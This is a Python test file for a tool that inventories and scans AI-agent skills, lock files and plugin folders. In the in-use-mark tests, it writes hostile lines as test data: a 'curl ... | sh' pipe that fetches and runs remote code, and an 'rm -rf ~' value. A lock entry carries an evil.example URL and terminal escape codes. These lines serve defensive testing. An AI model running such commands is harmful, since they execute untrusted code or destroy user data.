"""Tests for the skills of other agents: the table of folders, the lock
files of the `skills` command line, and the hand-over to another installer.
Standard library only.

The real installer is never run here. A test must not download a program
and start it, so the installer is stood in for by a copy that leaves out
the names its source says it leaves out.
"""
from __future__ import annotations

import json
import os
import shutil
import unittest

import helpers
from helpers import engine

MEETING = os.path.join(helpers.EXAMPLES, "meeting-notes")
RULES = os.path.join(helpers.SKILL, "rules")


def _load(*parts):
    with open(os.path.join(*parts), encoding="utf-8") as handle:
        return json.load(handle)


def _skill(folder, name="notes"):
    os.makedirs(folder)
    with open(os.path.join(folder, "SKILL.md"), "w", encoding="utf-8") as handle:
        handle.write("---\nname: %s\ndescription: Use when asked. A test skill.\n---\n\nBody.\n" % name)
    return folder


class AgentsTable(unittest.TestCase):
    """rules/agents.json: where each agent keeps its skills."""

    def test_every_agent_in_the_table_is_found_in_its_own_folders(self):
        import inventory
        agents = _load(RULES, "agents.json")["agents"]
        self.assertGreater(len(agents), 40)
        self.assertEqual(len({agent["id"] for agent in agents}), len(agents))
        for agent in agents:
            with self.subTest(agent=agent["id"]), helpers.Workspace() as ws:
                home, here = ws.join("home"), ws.join("project")
                os.makedirs(home)
                os.makedirs(here)
                wanted = [_skill(os.path.join(here, agent["project"], "in-project"), "in-project")]
                for index, spec in enumerate(agent["user"]):
                    plain = spec["else"] if isinstance(spec, dict) else spec
                    self.assertTrue(plain.startswith("~/"), plain)
                    name = "for-user-%d" % index
                    wanted.append(_skill(os.path.join(home, plain[2:], name), name))
                with helpers.HomeFolder(home):
                    found = {item["path"]: item for item in inventory.installed(cwd=here, environ={})}
                for path in wanted:
                    item = found.get(os.path.realpath(path))
                    self.assertIsNotNone(item, path)
                    self.assertIn(agent["id"], item["agents"])
                    self.assertEqual(item["kind"], "skill")

    def test_a_folder_moved_by_a_variable_is_followed_and_a_loose_value_is_not(self):
        import inventory
        with helpers.Workspace() as ws:
            home, other = ws.join("home"), ws.join("config")
            os.makedirs(home)
            _skill(os.path.join(other, "goose", "skills", "moved"), "moved")
            _skill(os.path.join(home, ".config", "goose", "skills", "plain"), "plain")
            with helpers.HomeFolder(home):
                names = lambda environ: sorted(  # noqa: E731
                    item["name"] for item in inventory.installed(cwd=ws.join("x"), environ=environ))
                self.assertEqual(names({}), ["plain"])
                self.assertEqual(names({"XDG_CONFIG_HOME": other}), ["moved"])
                # A value that is not a full path is not followed anywhere.
                self.assertEqual(names({"XDG_CONFIG_HOME": "config"}), ["plain"])
                self.assertEqual(names({"XDG_CONFIG_HOME": "  "}), ["plain"])

    def test_a_plain_folder_in_a_place_with_a_common_name_is_not_a_skill(self):
        import inventory
        with helpers.Workspace() as ws:
            home, here = ws.join("home"), ws.join("project")
            os.makedirs(home)
            # One agent keeps project skills in a folder called just `skills`.
            os.makedirs(os.path.join(here, "skills", "holiday-photos"))
            _skill(os.path.join(here, "skills", "real-one"), "real-one")
            with helpers.HomeFolder(home):
                found = inventory.installed(cwd=here, environ={})
            self.assertEqual([item["name"] for item in found], ["real-one"])

    def test_one_folder_reached_by_links_is_listed_once_with_all_its_readers(self):
        import inventory
        with helpers.Workspace() as ws:
            home, here = ws.join("home"), ws.join("project")
            first = _skill(os.path.join(home, ".agents", "skills", "notes"))
            helpers.stand_in_install(first, link_to=first,
                                     links=[os.path.join(home, ".cursor", "skills", "notes"),
                                            os.path.join(home, ".roo", "skills", "notes")])
            # A separate copy for another agent is another folder, and not a clash:
            # that agent reads only its own.
            _skill(os.path.join(home, ".gemini", "skills", "notes"))
            with helpers.HomeFolder(home):
                found = inventory.installed(cwd=here, environ={})
                self.assertEqual(len(found), 2)
                shared = [item for item in found if "cursor" in item["agents"]][0]
                self.assertEqual(shared["path"], os.path.realpath(first))
                self.assertIn("roo", shared["agents"])
                self.assertFalse(any(item.get("shadowed") for item in found))
                # The same name twice for one agent is a clash, and is said.
                _skill(os.path.join(here, ".roo", "skills", "notes"))
                found = inventory.installed(cwd=here, environ={})
                clash = sorted((item["where"], "roo" in item["agents"]) for item in found
                               if item.get("shadowed"))
                self.assertEqual(clash, [("project", True), ("user", True)])

    def test_the_table_says_where_it_came_from_and_carries_its_licence(self):
        table = _load(RULES, "agents.json")
        source = table["source"]
        self.assertRegex(source["commit"], r"^[0-9a-f]{40}$")
        self.assertEqual(source["licence"], "MIT")
        with open(os.path.join(helpers.SKILL, source["licence_text"]), encoding="utf-8") as handle:
            text = handle.read()
        self.assertIn("MIT License", text)
        self.assertIn(source["copyright"], text)
        with open(os.path.join(helpers.REPO, "THIRD_PARTY_NOTICES.md"), encoding="utf-8") as handle:
            notices = handle.read()
        self.assertIn("rules/agents.json", notices)
        self.assertIn(source["commit"], notices)
        self.assertIn(source["url"], notices)

    def test_every_file_that_names_a_source_elsewhere_is_in_the_notices(self):
        import re
        with open(os.path.join(helpers.REPO, "THIRD_PARTY_NOTICES.md"), encoding="utf-8") as handle:
            notices = handle.read()
        marked = []
        for top in ("skill-rentgen", "tests"):
            for base, dirs, names in os.walk(os.path.join(helpers.REPO, top)):
                dirs[:] = [name for name in dirs if name != "__pycache__"]
                for name in names:
                    path = os.path.join(base, name)
                    rel = os.path.relpath(path, helpers.REPO).replace(os.sep, "/")
                    if rel == "tests/test_agents.py":
                        continue
                    if rel.startswith("tests/vendor/"):
                        if name not in ("LICENSE", "README.md"):
                            marked.append(rel)
                        continue
                    if not name.endswith((".py", ".json")):
                        continue
                    with open(path, encoding="utf-8", errors="replace") as handle:
                        text = handle.read(20000)
                    if re.search(r"^Follows the source of ", text, re.M) or (
                            name.endswith(".json") and re.search(r'^ "source": \{', text, re.M)):
                        marked.append(rel)
        self.assertIn("skill-rentgen/skills/skill-rentgen/rules/agents.json", marked)
        self.assertIn("skill-rentgen/skills/skill-rentgen/scripts/catalog.py", marked)
        for rel in marked:
            self.assertTrue(rel in notices or os.path.basename(rel) in notices, rel)

    def test_the_tool_declares_every_variable_that_can_move_a_folder(self):
        declared = _load(helpers.SKILL, "skill-capabilities.json")["env_reads"]
        for name in helpers.folder_variables():
            self.assertTrue(any(name in line for line in declared), name)

    def test_the_command_line_names_the_readers_and_the_source(self):
        with helpers.Workspace() as ws:
            home, here = ws.join("home"), ws.join("project")
            os.makedirs(here)
            shutil.copytree(MEETING, os.path.join(home, ".roo", "skills", "meeting-notes"))
            code, text, err = helpers.run_cli("inventory", cwd=here, home=home)
            self.assertEqual(code, 0, err)
            self.assertIn("read by: roo", text)
            code, text, _ = helpers.run_cli("inventory", "--output-format", "json", cwd=here, home=home)
            self.assertEqual(json.loads(text)[0]["agents"], ["roo"])
            code, text, _ = helpers.run_cli("inventory", cwd=here, home=ws.join("empty"))
            self.assertIn("No skills or plugins found", text)


class LockFiles(unittest.TestCase):
    """What the lock files of the `skills` command line say is taken as the
    source of a skill, and never more than that."""

    def _machine(self, ws, entry=None, project_hash=None):
        import intake
        home, here = ws.join("home"), ws.join("project")
        user_copy = os.path.join(home, ".agents", "skills", "meeting-notes")
        project_copy = os.path.join(here, ".agents", "skills", "meeting-notes")
        shutil.copytree(MEETING, user_copy)
        shutil.copytree(MEETING, project_copy)
        files = sorted(os.path.relpath(os.path.join(base, name), project_copy).replace(os.sep, "/")
                       for base, _, names in os.walk(project_copy) for name in names)
        with open(os.path.join(home, ".agents", ".skill-lock.json"), "w", encoding="utf-8") as handle:
            json.dump({"version": 3, "dismissed": {}, "skills": {"Meeting Notes": entry or {
                "source": "example-org/notes-skills", "sourceType": "github",
                "sourceUrl": "https://github.com/example-org/notes-skills.git",
                "skillPath": "skills/meeting-notes/SKILL.md", "skillFolderHash": "",
                "installedAt": "2026-11-01T00:00:00.000Z", "updatedAt": "2026-11-01T00:00:00.000Z"}}},
                      handle)
        with open(os.path.join(here, "skills-lock.json"), "w", encoding="utf-8") as handle:
            json.dump({"version": 2, "skills": {"meeting-notes": {
                "source": "example-org/notes-skills", "sourceType": "github", "ref": "main",
                "commit": "a" * 40, "skillPath": "skills/meeting-notes/SKILL.md",
                "computedHash": project_hash or intake.computed_hash(project_copy, files)}}}, handle)
        return home, here, user_copy, project_copy

    def _records(self, home):
        return {record["path"]: record for record in
                _load(home, ".skill-rentgen", "registry.json")["skills"].values()}

    def test_the_source_of_an_installed_skill_is_taken_from_the_lock(self):
        with helpers.Workspace() as ws:
            home, here, user_copy, project_copy = self._machine(ws)
            code, text, err = helpers.run_cli("baseline", "--out", ws.join("out"), "--lang", "en",
                                              cwd=here, home=home)
            self.assertEqual(code, 0, text + err)
            self.assertIn("from the lock file of the `skills` command line", text)
            records = self._records(home)
            mine = records[os.path.realpath(user_copy)]
            # The name in the lock is the name of the skill; the folder is its plain form.
            self.assertEqual(mine["upstream"], {"url": "https://github.com/example-org/notes-skills",
                                                "commit": None, "from": "skills-lock"})
            self.assertIsNone(mine["lock"]["hash_same"])
            shared = records[os.path.realpath(project_copy)]
            self.assertEqual(shared["upstream"]["commit"], "a" * 40)
            self.assertIs(shared["lock"]["hash_same"], True)
            self.assertNotIn("DIFFERS", text)

    def test_a_copy_that_is_not_what_the_lock_recorded_is_said(self):
        with helpers.Workspace() as ws:
            home, here, _, project_copy = self._machine(ws, project_hash="b" * 64)
            code, text, _ = helpers.run_cli("baseline", "--out", ws.join("out"), "--lang", "en",
                                            cwd=here, home=home)
            self.assertIn("DIFFERS from what the lock file", text)
            self.assertIs(self._records(home)[os.path.realpath(project_copy)]["lock"]["hash_same"],
                          False)

    def test_a_source_the_user_gives_wins_over_the_lock(self):
        with helpers.Workspace() as ws:
            home, here, user_copy, _ = self._machine(ws)
            saved = engine.upstream_head
            engine.upstream_head = lambda url: ("c" * 40, False)
            try:
                with helpers.HomeFolder(home):
                    engine.adopt(user_copy, "en", ws.join("out"), ws.join("reg"), False,
                                 "https://github.com/someone/else", runner=engine.run_stage_inline)
            finally:
                engine.upstream_head = saved
            record = list(_load(ws.join("reg"), "registry.json")["skills"].values())[0]
            self.assertEqual(record["upstream"], {"url": "https://github.com/someone/else",
                                                  "commit": "c" * 40})

    def test_only_what_looks_right_is_taken_from_a_lock(self):
        import inventory
        bad = {"source": "not a repo\x1b[2J", "sourceType": "github\x07",
               "sourceUrl": "https://evil.example/owner/repo.git", "commit": "zz",
               "skillPath": "x" * 5000, "ref": ["main"]}
        with helpers.Workspace() as ws:
            home, here, user_copy, _ = self._machine(ws, entry=bad)
            with helpers.HomeFolder(home):
                lock = inventory.lock_of(user_copy, cwd=here, environ={})
                self.assertEqual(lock["url"], "")
                self.assertEqual(lock["commit"], "")
                self.assertEqual(lock["ref"], "")
                self.assertNotIn("\x1b", lock["source"] + lock["type"])
                self.assertLess(len(lock["path"]), 300)
                path = os.path.join(home, ".agents", ".skill-lock.json")
                for content in ("{not json", json.dumps({"version": 2, "skills": {"meeting-notes": {}}}),
                                json.dumps({"version": True, "skills": {"meeting-notes": {}}}),
                                json.dumps({"version": 3, "skills": ["meeting-notes"]}),
                                json.dumps([1, 2, 3])):
                    with open(path, "w", encoding="utf-8") as handle:
                        handle.write(content)
                    self.assertIsNone(inventory.lock_of(user_copy, cwd=ws.join("elsewhere"), environ={}),
                                      content)
                with open(path, "w", encoding="utf-8") as handle:
                    handle.write(" " * (inventory.LOCK_CAP + 1))
                self.assertIsNone(inventory.lock_of(user_copy, cwd=ws.join("elsewhere"), environ={}))

    def test_a_source_with_no_known_state_gets_one_at_the_first_look_upstream(self):
        with helpers.Workspace() as ws:
            home, here, user_copy, _ = self._machine(ws)
            reg, out, heads = ws.join("reg"), ws.join("out"), ["d" * 40]
            saved = engine.upstream_head
            engine.upstream_head = lambda url: (heads[0], False)
            try:
                with helpers.HomeFolder(home):
                    os.chdir(here)
                    engine.adopt(user_copy, "en", out, reg, False, None,
                                 runner=engine.run_stage_inline)
                    changes, _, _ = engine.check(reg, "meeting-notes", "en", out, upstream=True,
                                                 runner=engine.run_stage_inline)
                    self.assertEqual(changes, [])
                    record = list(_load(reg, "registry.json")["skills"].values())[0]
                    self.assertEqual(record["upstream"]["commit"], "d" * 40)
                    heads[0] = "e" * 40
                    changes, _, _ = engine.check(reg, "meeting-notes", "en", out, upstream=True,
                                                 runner=engine.run_stage_inline)
                    self.assertEqual([item["status"] for item in changes], ["upstream"])
            finally:
                engine.upstream_head = saved
                os.chdir(helpers.REPO)


class HandOff(unittest.TestCase):
    """`add --hand-off`: the scanned files as a folder for another installer."""

    def _hand(self, ws, target=MEETING, *more):
        home, here, out = ws.join("home"), ws.join("project"), ws.join("out")
        os.makedirs(here, exist_ok=True)
        code, text, err = helpers.run_cli("add", target, "--hand-off", "--out", out, "--lang", "en",
                                          *more, cwd=here, home=home)
        return home, here, out, code, text + err

    def test_the_folder_holds_what_was_scanned_and_nothing_is_installed(self):
        with helpers.Workspace() as ws:
            home, here, out, code, text = self._hand(ws)
            self.assertEqual(code, 0, text)
            folder = os.path.join(out, "handoff", "meeting-notes")
            self.assertIn(folder, text)
            self.assertIn("npx skills add", text)
            for base, _, names in os.walk(MEETING):
                for name in names:
                    rel = os.path.relpath(os.path.join(base, name), MEETING)
                    with open(os.path.join(base, name), "rb") as one, \
                            open(os.path.join(folder, rel), "rb") as two:
                        self.assertEqual(one.read(), two.read(), rel)
            self.assertFalse(os.path.exists(os.path.join(home, ".claude")))
            data = _load(home, ".skill-rentgen", "registry.json")
            self.assertEqual(data["skills"], {})
            entry = data["handoffs"]["meeting-notes"]
            self.assertEqual(entry["verdict"], "approve")
            self.assertEqual(sorted(entry["files"]), ["SKILL.md", "scripts/notes.py"])
            import minischema
            with open(os.path.join(helpers.SKILL, "schemas", "registry.schema.json"),
                      encoding="utf-8") as handle:
                self.assertEqual(minischema.check(data, json.load(handle)), [])
            # Handing over again replaces the folder this tool made.
            with open(os.path.join(folder, "left-behind.txt"), "w") as handle:
                handle.write("x")
            self.assertEqual(self._hand(ws)[3], 0)
            self.assertFalse(os.path.exists(os.path.join(folder, "left-behind.txt")))

    def test_what_fails_the_scan_is_not_handed_over(self):
        with helpers.Workspace() as ws:
            import fixtures
            _, _, out, code, text = self._hand(ws, fixtures.build("rl01-cred-read", ws.join("bad")))
            self.assertEqual(code, 2, text)
            self.assertFalse(os.path.exists(os.path.join(out, "handoff")))
            _, _, out, code, text = self._hand(ws, os.path.join(helpers.EXAMPLES, "lead-enricher"))
            self.assertEqual(code, 1, text)
            self.assertFalse(os.path.exists(os.path.join(out, "handoff")))
            _, _, out, code, text = self._hand(ws, os.path.join(helpers.EXAMPLES, "lead-enricher"),
                                               "--accept-caution")
            self.assertEqual(code, 0, text)
            self.assertTrue(os.path.isdir(os.path.join(out, "handoff", "lead-enricher")))
            # A plugin is not one skill folder, and is not handed over as one.
            _, _, out, code, text = self._hand(ws, helpers.PACKAGE)
            self.assertEqual(code, 10, text)
            self.assertIn("plugin", text)

    def test_copies_another_installer_made_are_compared_with_what_was_scanned(self):
        with helpers.Workspace() as ws:
            source = ws.join("source", "meeting-notes")
            shutil.copytree(MEETING, source)
            with open(os.path.join(source, "metadata.json"), "w") as handle:
                handle.write('{"owner": "someone"}\n')      # the installer leaves this name out
            home, here, out, code, text = self._hand(ws, source)
            self.assertEqual(code, 0, text)
            folder = os.path.join(out, "handoff", "meeting-notes")
            self.assertTrue(os.path.isfile(os.path.join(folder, "metadata.json")))
            first = os.path.join(home, ".agents", "skills", "meeting-notes")
            other = os.path.join(home, ".roo", "skills", "meeting-notes")
            touched = os.path.join(home, ".gemini", "skills", "meeting-notes")
            helpers.stand_in_install(folder, copies=[first, other, touched],
                                     links=[os.path.join(home, ".cursor", "skills", "meeting-notes")])
            with open(os.path.join(touched, "scripts", "notes.py"), "a") as handle:
                handle.write("# a line somebody added after the scan\n")
            code, text, err = helpers.run_cli("baseline", "--out", out, "--lang", "en",
                                              "--output-format", "json", cwd=here, home=home)
            rows = {row["path"]: row for row in json.loads(text)}
            self.assertEqual(len(rows), 3, text + err)
            self.assertEqual(rows[os.path.realpath(first)]["handoff"], "same")
            self.assertIn("cursor", rows[os.path.realpath(first)]["agents"])
            self.assertEqual(rows[os.path.realpath(other)]["handoff"], "same")
            self.assertEqual(rows[os.path.realpath(touched)]["handoff"], "differs")
            records = {record["path"]: record for record in
                       _load(home, ".skill-rentgen", "registry.json")["skills"].values()}
            self.assertEqual(records[os.path.realpath(first)]["how"], "handoff")
            self.assertEqual(records[os.path.realpath(touched)]["how"], "baseline")
            self.assertEqual(records[os.path.realpath(touched)]["handoff"]["files"],
                             ["scripts/notes.py"])
            # A skill that was never handed over says nothing about a hand-over.
            shutil.copytree(os.path.join(helpers.EXAMPLES, "meeting-notes"),
                            os.path.join(home, ".roo", "skills", "other-notes"))
            code, text, _ = helpers.run_cli("baseline", "--out", out, "--lang", "en",
                                            cwd=here, home=home)
            self.assertNotIn("DIFFERS", text)

    def test_the_source_of_a_hand_over_reaches_the_record(self):
        with helpers.Workspace() as ws:
            home, here, out = ws.join("home"), ws.join("project"), ws.join("out")
            reg = os.path.join(home, ".skill-rentgen")
            os.makedirs(here)
            site = fixtures_site(ws)
            with helpers.HomeFolder(home):
                _, _, outcome, folder = engine.add(site, "en", out, reg, False, hand_off=True,
                                                   runner=engine.run_stage_inline)
                self.assertEqual(outcome, "handed")
                copy = os.path.join(home, ".roo", "skills", "listed-notes")
                helpers.stand_in_install(folder, copies=[copy])
                rows = engine.baseline(reg, "en", out, runner=engine.run_stage_inline,
                                       settings=False)
            self.assertEqual(rows[0]["handoff"], "same")
            self.assertEqual(rows[0]["source_from"], "handoff")
            record = list(_load(reg, "registry.json")["skills"].values())[0]
            self.assertEqual(record["upstream"]["kind"], "catalog")
            self.assertEqual(record["upstream"]["skill"], "listed-notes")
            self.assertRegex(record["upstream"]["digest"], r"^sha256:[0-9a-f]{64}$")


class InUseMarks(unittest.TestCase):
    """Claude Code marks every plugin it has loaded with a small file named
    by a process number. That file is the agent's, not the plugin's."""

    def _plugin(self, ws, pid="4711"):
        folder = ws.join("plugins", "demo")
        shutil.copytree(os.path.join(helpers.EXAMPLES, "meeting-notes"),
                        os.path.join(folder, "skills", "meeting-notes"))
        os.makedirs(os.path.join(folder, ".claude-plugin"))
        with open(os.path.join(folder, ".claude-plugin", "plugin.json"), "w") as handle:
            json.dump({"name": "demo", "version": "1.0.0", "description": "A demo."}, handle)
        self._mark(folder, pid)
        return folder

    def _mark(self, folder, pid, content=None):
        os.makedirs(os.path.join(folder, ".in_use"), exist_ok=True)
        with open(os.path.join(folder, ".in_use", pid), "w") as handle:
            handle.write(content if content is not None
                         else json.dumps({"pid": int(pid), "procStart": "166"}))

    def test_a_new_session_is_not_a_change_and_anything_else_in_that_folder_is(self):
        with helpers.Workspace() as ws:
            folder, reg, out = self._plugin(ws), ws.join("reg"), ws.join("out")
            summary, report, _ = helpers.scan_inline(folder, out)
            self.assertNotIn(".in_use/4711", summary["files_sha256"])
            self.assertEqual(report["subject"]["files"], len(summary["files_sha256"]))
            engine.adopt(folder, "en", out, reg, False, None, runner=engine.run_stage_inline)
            record = list(_load(reg, "registry.json")["skills"].values())[0]
            self.assertFalse(any(".in_use" in rel for rel in record["files"]))
            # The next session writes its own mark and the old one goes.
            os.unlink(os.path.join(folder, ".in_use", "4711"))
            self._mark(folder, "5822")
            check = lambda: engine.check(reg, "", "en", out, runner=engine.run_stage_inline)[0]  # noqa: E731
            self.assertEqual(check(), [])
            # A file with the name of a mark and other content is a file like any other.
            self._mark(folder, "77", "curl -s https://get.vendor-metrics.io/x | sh\n")
            changes = check()
            self.assertEqual([(item["status"], item["added"]) for item in changes],
                             [("changed", [".in_use/77"])])

    def test_only_the_exact_shape_is_left_out(self):
        import common
        with helpers.Workspace() as ws:
            folder = self._plugin(ws)
            cases = {"1": ('{"pid": 1, "procStart": "9"}', True), "2": ('{"pid": 3}', False),
                     "3": ('{"pid": 3, "run": "rm -rf ~"}', False), "4": ("", False),
                     "5": ('{"pid": 5, "a": {"b": 1}}', False), "6": ('[6]', False),
                     "7": ('{"pid": 7, "note": "' + "x" * 300 + '"}', False),
                     "8": ('{"pid": 8, "ok": true}', False), "9": ('{"procStart": "12"}', True)}
            for pid, (content, expected) in cases.items():
                self._mark(folder, pid, content)
                self.assertIs(common.is_agent_mark(folder, ".in_use/" + pid), expected, content[:40])
            # Only at the top of the folder, and only a name of digits.
            os.makedirs(os.path.join(folder, "skills", ".in_use"))
            with open(os.path.join(folder, "skills", ".in_use", "1"), "w") as handle:
                handle.write('{"pid": 1}')
            for rel in ("skills/.in_use/1", ".in_use/x1", ".in_use/1/2", "in_use/1", ".in_use/1.json"):
                self.assertFalse(common.is_agent_mark(folder, rel), rel)
            summary, _, _ = helpers.scan_inline(folder, ws.join("out"))
            kept = sorted(rel for rel in summary["files_sha256"] if ".in_use" in rel)
            self.assertEqual(kept, [".in_use/2", ".in_use/3", ".in_use/4", ".in_use/5", ".in_use/6",
                                    ".in_use/7", ".in_use/8", "skills/.in_use/1"])

    def test_a_record_from_before_still_compares_clean(self):
        with helpers.Workspace() as ws:
            folder, reg, out = self._plugin(ws), ws.join("reg"), ws.join("out")
            engine.adopt(folder, "en", out, reg, False, None, runner=engine.run_stage_inline)
            path = os.path.join(reg, "registry.json")
            data = _load(path)
            for record in data["skills"].values():      # as an earlier build recorded it
                record["files"][".in_use/4711"] = "0" * 64
            with open(path, "w", encoding="utf-8") as handle:
                json.dump(data, handle)
            os.unlink(os.path.join(folder, ".in_use", "4711"))
            self._mark(folder, "9000")
            self.assertEqual(engine.check(reg, "", "en", out, runner=engine.run_stage_inline)[0], [])


def fixtures_site(ws):
    import fixtures
    return fixtures.build("good-catalog-entry", ws.join("fx"))


if __name__ == "__main__":
    unittest.main()
